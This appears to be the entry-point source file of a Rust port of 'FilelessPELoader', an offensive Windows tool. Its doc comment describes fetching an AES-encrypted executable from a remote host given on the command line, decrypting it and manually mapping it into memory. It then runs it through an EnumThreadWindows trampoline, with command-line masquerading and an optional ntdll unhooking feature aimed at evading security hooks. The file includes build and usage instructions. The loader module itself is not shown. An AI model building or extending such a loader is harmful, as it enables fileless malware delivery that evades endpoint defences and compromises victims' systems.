//! # FilelessPELoader — Rust rewrite
//!
//! Faithful, one-for-one port of `FilelessPELoader/FilelessPELoader.cpp`
//! (C++ original by SAAD AHLA, MIT licensed) plus the companion
//! `aes.py` payload-cryptor.
//!
//! Pipeline (identical to the C++ `main`):
//!   1. `GetData`   — fetch AES-256-CBC encrypted PE + key over WinHTTP GET
//!   2. `decrypt_aes` — wincrypt (advapi32) CryptAcquireContextW / SHA-256 /
//!                      CryptDeriveKey(CALG_AES_256) / CryptDecrypt
//!   3. `pe_loader`   — manual map: header parse, preferred-base alloc with
//!                      NtUnmapViewOfSection fallback, section copy, IAT repair
//!                      (+ cmdline-masquerade & exit-hook redirection),
//!                      entrypoint execution via EnumThreadWindows trampoline.
//!   4. (`unhook` feature only) getNtdll/Unhook parity — defined in the C++
//!      but never invoked there; gated behind a cargo feature for parity.
//!
//! Build (on Windows, MSVC toolchain):
//!   cargo build --release --target x86_64-pc-windows-msvc
//! Usage:
//!   fileless_pe_loader.exe <Host> <Port> <CipherResource> <KeyResource>

// Keep the exact panic-free style of the C++ original: on fatal errors we
// terminate like `exit(0)` did, never unwinding through mapped code.
#![cfg_attr(not(target_os = "windows"), allow(dead_code))]

#[cfg(target_os = "windows")]
mod loader;

#[cfg(target_os = "windows")]
fn main() {
    loader::run();
}

// The project targets Windows only (WinHTTP/wincrypt/manual-map). On other
// hosts print usage so CI-style lint builds still link.
#[cfg(not(target_os = "windows"))]
fn main() {
    eprintln!("[!] fileless_pe_loader is a Windows-only artifact (WinHTTP + wincrypt + manual PE mapping).");
    eprintln!("[!] Build with: cargo build --release --target x86_64-pc-windows-msvc");
    std::process::exit(1);
}
